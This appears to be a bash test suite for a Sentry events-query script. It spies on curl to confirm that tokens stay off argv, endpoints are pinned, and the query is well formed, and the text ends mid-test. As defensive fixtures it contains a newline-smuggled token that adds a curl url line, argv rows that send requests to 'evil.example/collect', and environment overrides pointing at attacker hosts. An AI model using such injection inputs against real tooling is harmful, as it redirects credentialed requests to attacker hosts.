#!/usr/bin/env bash
#
# Tests for scripts/sentry-issue.sh's organization-events modes (--host-events / --liveness),
# added by #7481 and reviewed into existence: those ~200 lines shipped with zero behavioural coverage,
# and eight independent mutations of them left every other suite in the PR fully green —
# including dropping `level:fatal` (which reopens #7481 defect 1, false-FAILing every
# rehearsal), dropping `field=detail` (the verdict-without-a-cause incident this route exists
# to end), and un-pinning PINNED_ORG (defect 2, verbatim).
#
# WHY A CURL SPY. Every one of those mutations perturbs the OUTBOUND REQUEST and nothing else
# — same exit code, same stdout shape, same everything a stubbed-reader test can see. The
# only assertion surface that can distinguish them is the argv the SUT hands curl, so that is
# what this suite reads. A stub that answered identically regardless of arguments would be
# the "fixture cannot express the difference" shape the repo's own learnings name.
#
# Run: bash scripts/sentry-issue-discover.test.sh
set -uo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SUT="$ROOT/scripts/sentry-issue.sh"
TMP="$(mktemp -d -t sidisc.XXXXXXXX)" || { echo "mktemp failed" >&2; exit 2; }
trap 'rm -rf "$TMP"' EXIT

passes=0; fails=0
FAILURES=()
pass() { passes=$((passes + 1)); printf '  ok   %s\n' "$1"; }
fail() {
  fails=$((fails + 1)); FAILURES+=("$1")
  printf '  FAIL %s\n' "$1"
  [[ -n "${2:-}" ]] && printf '       %s\n' "$2"
  return 0
}

printf '\n=== sentry-issue organization-events modes ===\n\n'
[[ -r "$SUT" ]] || { echo "SUT not readable at $SUT" >&2; exit 2; }

# A curl spy: records the full argv, returns a canned organization-events body, exits with $SPY_HTTP.
mkdir -p "$TMP/bin"
cat > "$TMP/bin/curl" <<'SPY'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$SPY_ARGV"
printf '%s\n' "$@" >> "${SPY_ARGV}.lines"
# stdin carries the curl config (the bearer header); record it beside argv.
[ -t 0 ] || cat >> "${SPY_ARGV}.stdin"
_out=""; _prev=""
for a in "$@"; do [[ "$_prev" == "-o" ]] && _out="$a"; _prev="$a"; done
[[ -n "$_out" ]] && printf '%s' "${SPY_BODY:-{\"data\":[]\}}" > "$_out"
printf '%s' "${SPY_HTTP:-200}"
exit 0
SPY
chmod +x "$TMP/bin/curl"

ARGV="$TMP/argv.txt"
run() {  # $1 = SPY_HTTP, rest = SUT args
  local http="$1"; shift
  : > "$ARGV"
  : > "${ARGV}.lines"
  PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" SPY_HTTP="$http" \
    SENTRY_ISSUE_RO_TOKEN='ro-fake-not-a-credential' \
    bash "$SUT" "$@" 2>"$TMP/err" ; echo $? > "$TMP/rc"
}
rc() { cat "$TMP/rc"; }
argv() { cat "$ARGV" 2>/dev/null; }
ORACLE_SCRIPT="$ROOT/scripts/lib/sentry-curl-argv-contract.py"
ORACLE_LAST_DIAG=""
argv_contract_ok() {
  [[ -f "${ARGV}.lines" ]] || return 1
  python3 "$ORACLE_SCRIPT" "${ARGV}.lines" >/dev/null 2>&1
}
argv_contract_rejects_with() { # <required-diagnostic...>
  local stdout_file="$TMP/oracle.stdout" stderr_file="$TMP/oracle.stderr"
  local stdout_val stderr_val rc expected
  ORACLE_LAST_DIAG=""
  if (( $# == 0 )); then
    ORACLE_LAST_DIAG="contract helper called with zero expected diagnostics"
    printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
    return 2
  fi
  if [[ ! -f "${ARGV}.lines" ]]; then
    ORACLE_LAST_DIAG="argv capture missing: ${ARGV}.lines"
    printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
    return 1
  fi
  if python3 "$ORACLE_SCRIPT" "${ARGV}.lines" >"$stdout_file" 2>"$stderr_file"; then
    rc=0
  else
    rc=$?
  fi
  stdout_val="$(cat "$stdout_file")"
  stderr_val="$(cat "$stderr_file")"
  if (( rc != 1 )); then
    ORACLE_LAST_DIAG="expected rc=1 got rc=${rc}; stdout=[${stdout_val}] stderr=[${stderr_val}]"
    printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
    return 1
  fi
  if [[ -s "$stdout_file" ]]; then
    ORACLE_LAST_DIAG="expected empty stdout (rc=${rc}); stdout=[${stdout_val}] stderr=[${stderr_val}]"
    printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
    return 1
  fi
  if [[ "$stderr_val" == *Traceback* ]]; then
    ORACLE_LAST_DIAG="unexpected traceback on stderr (rc=${rc}); stdout=[${stdout_val}] stderr=[${stderr_val}]"
    printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
    return 1
  fi
  for expected in "$@"; do
    if [[ -z "$expected" ]]; then
      ORACLE_LAST_DIAG="empty expected diagnostic conjunct"
      printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
      return 2
    fi
    if [[ "$stderr_val" != *"$expected"* ]]; then
      ORACLE_LAST_DIAG="missing conjunct=[${expected}] rc=${rc}; stdout=[${stdout_val}] stderr=[${stderr_val}]"
      printf '       oracle-mismatch: %s\n' "$ORACLE_LAST_DIAG" >&2
      return 1
    fi
  done
  return 0
}

run_oracle_channel_controls() {
  local ARGV="$TMP/ctrl.argv"
  local ORACLE_SCRIPT="$ORACLE_SCRIPT"
  local ORACLE_LAST_DIAG=""
  local diag="curl carries effective -G/--get 0 time(s), wanted exactly one"
  local err_file="$TMP/ctrl.err" err_text rc
  printf '%s\n' --disable --noproxy '*' --retry-max-time -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"

  # Real parser proper-stderr positive control
  if ! argv_contract_rejects_with "$diag" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control rejected valid stderr diagnostic (%s)\n' "$ORACLE_LAST_DIAG" >&2
    return 1
  fi
  if [[ -s "$err_file" ]]; then
    printf 'FATAL: discover oracle channel positive control emitted unexpected stderr: %s\n' "$(cat "$err_file")" >&2
    return 1
  fi

  # Real parser missing-conjunct mismatch-detail control
  if argv_contract_rejects_with "missing sentinel diagnostic" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control accepted a missing conjunct\n' >&2
    return 1
  else
    rc=$?
  fi
  err_text="$(cat "$err_file")"
  if (( rc != 1 )) || [[ "$err_text" != *"missing conjunct=[missing sentinel diagnostic]"* ]] || [[ "$err_text" != *"rc=1"* ]] || [[ "$err_text" != *"stdout=[]"* ]] || [[ "$err_text" != *"$diag"* ]]; then
    printf 'FATAL: discover oracle missing-conjunct detail incomplete (rc=%d err=%s)\n' "$rc" "$err_text" >&2
    return 1
  fi

  # Stdout-only decoy control
  cat > "$TMP/stub_stdout_only.py" <<'PY'
import sys
print("curl carries effective -G/--get 0 time(s), wanted exactly one")
sys.exit(1)
PY
  ORACLE_SCRIPT="$TMP/stub_stdout_only.py"
  if argv_contract_rejects_with "$diag" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control accepted stdout-only diagnostic\n' >&2
    return 1
  else
    rc=$?
  fi
  err_text="$(cat "$err_file")"
  if (( rc != 1 )) || [[ "$err_text" != *"expected empty stdout"* ]] || [[ "$err_text" != *"rc=1"* ]] || [[ "$err_text" != *"stdout=[${diag}]"* ]] || [[ "$err_text" != *"stderr=[]"* ]]; then
    printf 'FATAL: discover oracle stdout-only mismatch detail incomplete (rc=%d err=%s)\n' "$rc" "$err_text" >&2
    return 1
  fi

  # Newline-only stdout decoy control (0-byte stdout pin, not command-substitution-stripped)
  cat > "$TMP/stub_newline_stdout.py" <<'PY'
import sys
sys.stdout.write("\n")
print("curl carries effective -G/--get 0 time(s), wanted exactly one", file=sys.stderr)
sys.exit(1)
PY
  ORACLE_SCRIPT="$TMP/stub_newline_stdout.py"
  if argv_contract_rejects_with "$diag" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control accepted newline-only stdout\n' >&2
    return 1
  else
    rc=$?
  fi
  err_text="$(cat "$err_file")"
  if (( rc != 1 )) || [[ "$err_text" != *"expected empty stdout"* ]]; then
    printf 'FATAL: discover oracle newline-stdout mismatch detail incomplete (rc=%d err=%s)\n' "$rc" "$err_text" >&2
    return 1
  fi

  # rc-2 decoy control
  cat > "$TMP/stub_rc2.py" <<'PY'
import sys
print("curl carries effective -G/--get 0 time(s), wanted exactly one", file=sys.stderr)
sys.exit(2)
PY
  ORACLE_SCRIPT="$TMP/stub_rc2.py"
  if argv_contract_rejects_with "$diag" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control accepted rc=2\n' >&2
    return 1
  else
    rc=$?
  fi
  err_text="$(cat "$err_file")"
  if (( rc != 1 )) || [[ "$err_text" != *"expected rc=1 got rc=2"* ]] || [[ "$err_text" != *"stdout=[]"* ]] || [[ "$err_text" != *"$diag"* ]]; then
    printf 'FATAL: discover oracle rc-2 mismatch detail incomplete (rc=%d err=%s)\n' "$rc" "$err_text" >&2
    return 1
  fi

  # Traceback decoy control
  cat > "$TMP/stub_traceback.py" <<'PY'
import sys
print("Traceback (most recent call last):", file=sys.stderr)
print("curl carries effective -G/--get 0 time(s), wanted exactly one", file=sys.stderr)
sys.exit(1)
PY
  ORACLE_SCRIPT="$TMP/stub_traceback.py"
  if argv_contract_rejects_with "$diag" 2>"$err_file"; then
    printf 'FATAL: discover oracle channel control accepted Traceback on stderr\n' >&2
    return 1
  else
    rc=$?
  fi
  err_text="$(cat "$err_file")"
  if (( rc != 1 )) || [[ "$err_text" != *"unexpected traceback"* ]]; then
    printf 'FATAL: discover oracle traceback mismatch detail incomplete (rc=%d err=%s)\n' "$rc" "$err_text" >&2
    return 1
  fi
}
channel_p0=$passes; channel_f0=$fails
run_oracle_channel_controls || exit 1
if (( passes != channel_p0 || fails != channel_f0 )); then
  printf 'FATAL: discover oracle channel controls leaked parent counters (before=%d/%d after=%d/%d)\n' "$channel_p0" "$channel_f0" "$passes" "$fails" >&2
  exit 1
fi


H=soleur-git-data-rehearsal-30649892865

# ── the bearer rides curl's STDIN config channel, never argv ─────────────────────────
# Both halves asserted, never either-or: the header is on stdin AND the token is in no argv line.
rm -f "${ARGV}.stdin"
run 200 --host-events "$H" --stats-period 30d >/dev/null
if [[ "$(cat "${ARGV}.stdin" 2>/dev/null)" == 'header = "Authorization: Bearer ro-fake-not-a-credential"' ]] \
   && ! argv | grep -cF -- 'ro-fake-not-a-credential' >/dev/null && ! argv | grep -ciE -- 'Bearer|Authorization' >/dev/null; then
  pass "the bearer is on curl's stdin config and ABSENT from argv"
else
  fail "the bearer is on curl's stdin config and ABSENT from argv" "stdin=$(cat "${ARGV}.stdin" 2>/dev/null | cut -c1-60) argv=$(argv | head -1 | cut -c1-120)"; fi
: > "$ARGV"
PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" SPY_HTTP=200 \
  SENTRY_ISSUE_RO_TOKEN=$'ro-bad\nurl = "https://attacker.example/"' \
  bash "$SUT" --host-events "$H" --stats-period 30d >/dev/null 2>&1; _bad_rc=$?
if [[ "$_bad_rc" -ne 0 && ! -s "$ARGV" ]]; then
  pass "a newline-bearing token makes ZERO curl calls and exits non-zero"
else
  fail "a newline-bearing token makes ZERO curl calls and exits non-zero" "rc=$_bad_rc calls=$(wc -l < "$ARGV")"; fi

# ── the query composition — the half no stubbed-reader test can see ────────────────
run 200 --host-events "$H" --stats-period 30d >/dev/null
if argv | grep -cF >/dev/null -- 'dataset=errors'; then
  pass "host-events selects the errors dataset explicitly (#14247)"
else
  fail "host-events selects the errors dataset explicitly (#14247)" "$(argv | head -1)"
fi
if argv_contract_ok; then
  pass "host-events sends dataset=errors through curl -G query encoding"
else
  fail "host-events sends dataset=errors through curl -G query encoding" "$(argv | head -1)"
fi

# Oracle self-tests: the runtime-artifact oracle must reject option-operand slides,
# end-of-options text, duplicate datasets on every curl query channel, encoded or opaque
# curl operand forms, explicit method/body-write overrides, and endpoint-misspelled URLs.
# The positive row proves it is not a constant reject.
cp "${ARGV}.lines" "$TMP/argv.lines.good"
printf '%s\n' --disable --noproxy '*' -sS --max-time 30 -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_ok; then
  pass "the curl argv oracle accepts the compliant shape"
else
  fail "the curl argv oracle accepts the compliant shape"
fi
printf '%s\n' --disable --noproxy '*' --retry-max-time -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries effective -G/--get 0 time(s), wanted exactly one"; then
  pass "the curl argv oracle rejects -G consumed as --retry-max-time's operand"
else
  fail "the curl argv oracle rejects -G consumed as --retry-max-time's operand"
fi
printf '%s\n' --disable --noproxy '*' -- --get --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries effective -G/--get 0 time(s), wanted exactly one" "curl carries 6 request URL operand(s), wanted exactly one" "--data-urlencode carries dataset values [], wanted exactly ['errors']" "request carries dataset values [] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects --get after the end-of-options marker"
else
  fail "the curl argv oracle rejects --get after the end-of-options marker"
fi
printf '%s\n' --disable --noproxy '*' --retry-max-time --data-urlencode dataset=errors -G --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 2 request URL operand(s), wanted exactly one" "--data-urlencode carries dataset values [], wanted exactly ['errors']" "request carries dataset values [] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects --data-urlencode consumed as --retry-max-time's operand"
else
  fail "the curl argv oracle rejects --data-urlencode consumed as --retry-max-time's operand"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --data-urlencode dataset=spans --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "--data-urlencode carries dataset values ['errors', 'spans'], wanted exactly ['errors']" "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a second dataset in --data-urlencode"
else
  fail "the curl argv oracle rejects a second dataset in --data-urlencode"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --url-query dataset=spans --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a second dataset in --url-query"
else
  fail "the curl argv oracle rejects a second dataset in --url-query"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/?dataset=spans' > "${ARGV}.lines"
if argv_contract_rejects_with "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a second dataset on the request URL"
else
  fail "the curl argv oracle rejects a second dataset on the request URL"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events?dataset=spans' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 0 organization-events URL(s), wanted exactly one" "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a dataset on an events URL without the pinned slash"
else
  fail "the curl argv oracle rejects a dataset on an events URL without the pinned slash"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/?%64ataset=spans' > "${ARGV}.lines"
if argv_contract_rejects_with "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a percent-encoded second dataset key"
else
  fail "the curl argv oracle rejects a percent-encoded second dataset key"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --data-urlencode '%64ataset=spans' --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "--data-urlencode carries dataset values ['errors', 'spans'], wanted exactly ['errors']" "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a percent-encoded dataset key in --data-urlencode"
else
  fail "the curl argv oracle rejects a percent-encoded dataset key in --data-urlencode"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --url-query '%64ataset=spans' --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "request carries dataset values ['errors', 'spans'] across URL, --data-urlencode, and --url-query; wanted exactly ['errors']"; then
  pass "the curl argv oracle rejects a percent-encoded dataset key in --url-query"
else
  fail "the curl argv oracle rejects a percent-encoded dataset key in --url-query"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --url-query '+dataset=spans' --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 1 opaque plus/bare/@file data/url-query operand(s), outside the fixed literal query contract"; then
  pass "the curl argv oracle rejects curl's opaque plus-prefixed url-query form"
else
  fail "the curl argv oracle rejects curl's opaque plus-prefixed url-query form"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --data-urlencode 'dataset@/tmp/spans' --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 1 opaque plus/bare/@file data/url-query operand(s), outside the fixed literal query contract"; then
  pass "the curl argv oracle rejects curl's opaque dataset@file urlencode form"
else
  fail "the curl argv oracle rejects curl's opaque dataset@file urlencode form"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --data dataset=spans --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 1 raw body/write option(s), outside the fixed query contract"; then
  pass "the curl argv oracle rejects raw --data as a second query channel"
else
  fail "the curl argv oracle rejects raw --data as a second query channel"
fi
printf '%s\n' --disable --noproxy '*' -G -X PUT --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 1 explicit method override(s), outside the fixed GET contract"; then
  pass "the curl argv oracle rejects an explicit method override beside -G"
else
  fail "the curl argv oracle rejects an explicit method override beside -G"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' 'https://example.invalid/not-events' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 2 request URL operand(s), wanted exactly one"; then
  pass "the curl argv oracle rejects a second non-events request URL"
else
  fail "the curl argv oracle rejects a second non-events request URL"
fi
printf '%s\n' --disable --noproxy '*' -G -m 20 -g --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_ok; then
  pass "the curl argv oracle accepts the modelled short timeout and globoff flags"
else
  fail "the curl argv oracle accepts the modelled short timeout and globoff flags"
fi
printf '%s\n' --disable --noproxy '*' -G --no-progress-meter 'https://evil.example/collect' --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries unrecognized option(s) --no-progress-meter outside the fixed argv contract" "curl carries 2 request URL operand(s), wanted exactly one"; then
  pass "the curl argv oracle rejects an unrecognized boolean spelling instead of swallowing its next URL"
else
  fail "the curl argv oracle rejects an unrecognized boolean spelling instead of swallowing its next URL"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' --next 'https://evil.example/collect' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries unrecognized option(s) --next outside the fixed argv contract" "curl carries 2 request URL operand(s), wanted exactly one"; then
  pass "the curl argv oracle rejects a curl operation separator and second request"
else
  fail "the curl argv oracle rejects a curl operation separator and second request"
fi
printf '%s\n' --disable --noproxy '*' -G --path-as-is 'https://evil.example/collect' --data-urlencode dataset=errors --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries unrecognized option(s) --path-as-is outside the fixed argv contract" "curl carries 2 request URL operand(s), wanted exactly one"; then
  pass "the curl argv oracle rejects a valid but unmodelled boolean spelling"
else
  fail "the curl argv oracle rejects a valid but unmodelled boolean spelling"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config /tmp/evil-curl-config 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries a config operand outside the fixed stdin '-' contract"; then
  pass "the curl argv oracle rejects a file curl config operand"
else
  fail "the curl argv oracle rejects a file curl config operand"
fi
printf '%s\n' --disable --noproxy '*' -G --data-urlencode dataset=errors --config - --config - 'https://example.invalid/api/0/organizations/example/events/' > "${ARGV}.lines"
if argv_contract_rejects_with "curl carries 2 config operands, wanted at most one stdin config"; then
  pass "the curl argv oracle rejects duplicate curl config operands"
else
  fail "the curl argv oracle rejects duplicate curl config operands"
fi
cp "$TMP/argv.lines.good" "${ARGV}.lines"
if argv | grep -cF >/dev/null -- "query=host_name:${H} level:fatal"; then
  pass "host-events filters on level:fatal AT THE EVENT LEVEL (#7481 defect 1)"
else
  fail "host-events filters on level:fatal AT THE EVENT LEVEL (#7481 defect 1)" "$(argv | head -1)"
fi
for f in timestamp level host_name stage rc detail action; do
  if argv | grep -cF >/dev/null -- "field=$f"; then
    pass "host-events projects field=$f"
  else
    fail "host-events projects field=$f" "dropping field=detail restores the verdict-without-a-cause incident"
  fi
done
# (#8210) NEWEST-FIRST IS PART OF THE CONTRACT, and it was lost once already: the edit that added
# `field=action` REPLACED the `sort=-timestamp` line instead of sitting beside it, and no arm
# here noticed. Every consumer prints `.data[] | head -20`, so on a host with more than 20
# fatals Sentry's default order decides which 20 the operator reads — a stale cause shown, the
# current one hidden. Pinned by exact spelling because `-timestamp` vs `timestamp` is the
# whole difference.
if argv | grep -cF >/dev/null -- 'sort=-timestamp'; then
  pass "host-events sorts NEWEST-FIRST (sort=-timestamp)"
else
  fail "host-events sorts NEWEST-FIRST (sort=-timestamp)" "$(argv | head -1)"
fi

# ── (#8210) --stage: the callee half of the rung-2 reboot probe's read ──────────────
# The capture suite pins that the CALLER passes `--stage luks_reopen_ok`; nothing pinned what
# this script DID with it. Review measured three mutations all green: the term left at
# `level:fatal` (--stage ignored — the reboot probe then never sees the level:info success row
# and reports TRANSIENT on every rehearsal), the shape validator deleted, and the credential
# pins (`--disable --noproxy '*'`) dropped. Four rows, on the same curl spy.
run 200 --host-events "$H" --stats-period 30d --stage luks_reopen_ok >/dev/null
if argv | grep -cF >/dev/null -- "query=host_name:${H} stage:luks_reopen_ok"; then
  pass "--stage replaces the level:fatal term with stage:<name> (the info success row is reachable)"
else
  fail "--stage replaces the level:fatal term with stage:<name>" "$(argv | head -1)"; fi
if argv | grep -cF >/dev/null -- 'level:fatal'; then
  fail "--stage leaves NO level:fatal term in the query (a fatal-pinned read cannot see level:info)" "$(argv | head -1)"
else
  pass "--stage leaves NO level:fatal term in the query"; fi
if argv | grep -cF >/dev/null -- 'field=action'; then pass "--stage projects field=action (the reboot verdict discriminates on it)"; else
  fail "--stage projects field=action" "$(argv | head -1)"; fi
# The spy records `$*`, so the shell-quoted '*' arrives as a bare `*`.
if head -1 "$ARGV" | grep -cE >/dev/null -- "^--disable --noproxy \* "; then
  pass "the credentialed curl argv BEGINS --disable --noproxy * (Rule D pins survive the --stage path)"
else
  fail "the credentialed curl argv BEGINS --disable --noproxy *" "$(head -1 "$ARGV" | cut -c1-120)"; fi
run 200 --host-events "$H" --stats-period 30d --stage 'x;y' >/dev/null
if [[ "$(rc)" -eq 64 ]]; then pass "--stage with a non-identifier value is refused (rc 64), never interpolated"; else
  fail "--stage with a non-identifier value is refused (rc 64)" "rc=$(rc)"; fi
run 200 --liveness "$H" --stage luks_reopen_ok >/dev/null
if [[ "$(rc)" -eq 64 ]]; then pass "--stage outside --host-events is refused (rc 64)"; else
  fail "--stage outside --host-events is refused (rc 64)" "rc=$(rc)"; fi
# Restore the baseline host-events argv the pin rows below read.
run 200 --host-events "$H" --stats-period 30d >/dev/null

# ── the pins — defect 2, on all three operands ────────────────────────────────────
if argv | grep -cF >/dev/null -- 'project=4511404943671376'; then pass "the project id is PINNED into the request"; else
  fail "the project id is PINNED into the request" "$(argv | head -1)"; fi
if argv | grep -cF >/dev/null -- 'https://jikigai-eu.sentry.io/api/0/organizations/jikigai-eu/events/'; then
  pass "org AND host are pinned into the URL"
else
  fail "org AND host are pinned into the URL" "$(argv | head -1)"; fi
# ...and a hostile environment cannot move any of them. This is defect 2's actual test:
# the caller runs under `doppler run -c prd_terraform`, which exports the whole config.
: > "$ARGV"
PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" SPY_HTTP=200 \
  SENTRY_ISSUE_RO_TOKEN='ro-fake' SENTRY_ORG='attacker-org' SENTRY_API_HOST='evil.example.com' \
  bash "$SUT" --host-events "$H" --stats-period 30d >/dev/null 2>&1
if argv | grep -cF >/dev/null 'jikigai-eu.sentry.io/api/0/organizations/jikigai-eu/events/' \
   && ! argv | grep -cF >/dev/null 'evil.example.com' && ! argv | grep -cF >/dev/null 'attacker-org'; then
  pass "SENTRY_ORG and SENTRY_API_HOST in the environment CANNOT redirect an organization-events read"
else
  fail "SENTRY_ORG and SENTRY_API_HOST in the environment CANNOT redirect an organization-events read" "$(argv | head -1)"
fi

# ── the liveness anchor must EXCLUDE its host, or it is vacuous when it matters ────
run 200 --liveness "$H" --stats-period 90d >/dev/null
if argv | grep -cF >/dev/null -- 'dataset=errors'; then
  pass "liveness selects the errors dataset explicitly (#14247)"
else
  fail "liveness selects the errors dataset explicitly (#14247)" "$(argv | head -1)"
fi
if argv_contract_ok; then
  pass "liveness sends dataset=errors through curl -G query encoding"
else
  fail "liveness sends dataset=errors through curl -G query encoding" "$(argv | head -1)"
fi
if argv | grep -cF >/dev/null -- "query=!host_name:${H}"; then
  pass "liveness EXCLUDES the anchored host (a bare host_name: makes it vacuous)"
else
  fail "liveness EXCLUDES the anchored host (a bare host_name: makes it vacuous)" "$(argv | head -1)"
fi
if argv | grep -cF >/dev/null -- 'field=count()' && ! argv | grep -cF >/dev/null -- 'field=detail'; then
  pass "liveness projects a COUNT only — never event content into a public artifact"
else
  fail "liveness projects a COUNT only — never event content into a public artifact" "$(argv | head -1)"
fi

# ── the terminal exit contract: 401 and 403 are DISTINCT and not retryable ─────────
run 401 --host-events "$H" --stats-period 30d >/dev/null
if [[ "$(rc)" == "77" ]]; then pass "401 exits 77 (distinct, terminal)"; else
  fail "401 exits 77 (distinct, terminal)" "rc=$(rc)"; fi
run 403 --host-events "$H" --stats-period 30d >/dev/null
if [[ "$(rc)" == "78" ]]; then pass "403 exits 78 (distinct, terminal)"; else
  fail "403 exits 78 (distinct, terminal)" "rc=$(rc)"; fi
if grep -q 'DETERMINISTIC' "$TMP/err"; then pass "a terminal refusal SAYS it is deterministic"; else
  fail "a terminal refusal SAYS it is deterministic" "$(head -1 "$TMP/err")"; fi

# ── shape before count: a 200 whose body is not an organization-events object must not read clean ──
: > "$ARGV"
PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" SPY_HTTP=200 SPY_BODY='<html>captive portal</html>' \
  SENTRY_ISSUE_RO_TOKEN='ro-fake' bash "$SUT" --host-events "$H" --stats-period 30d >/dev/null 2>"$TMP/err"
if [[ "$?" != "0" ]] || grep -q 'not an organization-events result object' "$TMP/err"; then
  pass "an HTTP 200 with a non-organization-events body is refused, not read as zero events"
else
  fail "an HTTP 200 with a non-organization-events body is refused, not read as zero events" "$(head -1 "$TMP/err")"
fi

# ── input validation: the host is interpolated into a search query ─────────────────
for bad in 'a b' 'a"b' 'x AND level:info' '../etc'; do
  PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" bash "$SUT" --host-events "$bad" --stats-period 30d >/dev/null 2>&1
  if [[ "$?" == "64" ]]; then pass "a host name outside the charset is refused: [$bad]"; else
    fail "a host name outside the charset is refused: [$bad]" "rc=$?"; fi
done
PATH="$TMP/bin:$PATH" bash "$SUT" --host-events "$H" --start 2026-01-01T00:00:00 >/dev/null 2>&1
[[ "$?" == "64" ]] && pass "--start without --end is refused (Sentry rejects one without the other)" \
                   || fail "--start without --end is refused"
PATH="$TMP/bin:$PATH" bash "$SUT" --host-events "$H" --start 2026-01-01T00:00:00 --end 2026-01-02T00:00:00 --stats-period 30d >/dev/null 2>&1
[[ "$?" == "64" ]] && pass "--stats-period and --start/--end are mutually exclusive" \
                   || fail "--stats-period and --start/--end are mutually exclusive"

# ── ADMISSIBILITY: the window the CAPTURE SCRIPT builds must parse here ────────────
# The consult maps `--window '30 DAY'` to a Sentry stats-period. Nothing pinned the mapping,
# so `${n} DAY` instead of `${n}d` would make EVERY consult exit 64 in production while the
# capture suite — which stubs this reader — stayed green. That is #7481's originating
# incident restored. This arm runs the REAL parser against the REAL producer's output.
CAP="$ROOT/scripts/followthroughs/git-data-rung2-evidence-capture.sh"
if [[ -r "$CAP" ]]; then
  _w=$(sed -n '/^_sentry_window_args() {/,/^}/p' "$CAP")
  _args=$(SENTRY_SINCE="" WINDOW="30 DAY"; eval "$_w"; _sentry_window_args | tr '\n' ' ')
  PATH="$TMP/bin:$PATH" SPY_ARGV="$ARGV" SPY_HTTP=200 SENTRY_ISSUE_RO_TOKEN='ro-fake' \
    bash "$SUT" --host-events "$H" $_args >/dev/null 2>"$TMP/err"
  if [[ "$?" != "64" ]]; then
    pass "the window the capture script emits is ADMISSIBLE to this reader ($_args)"
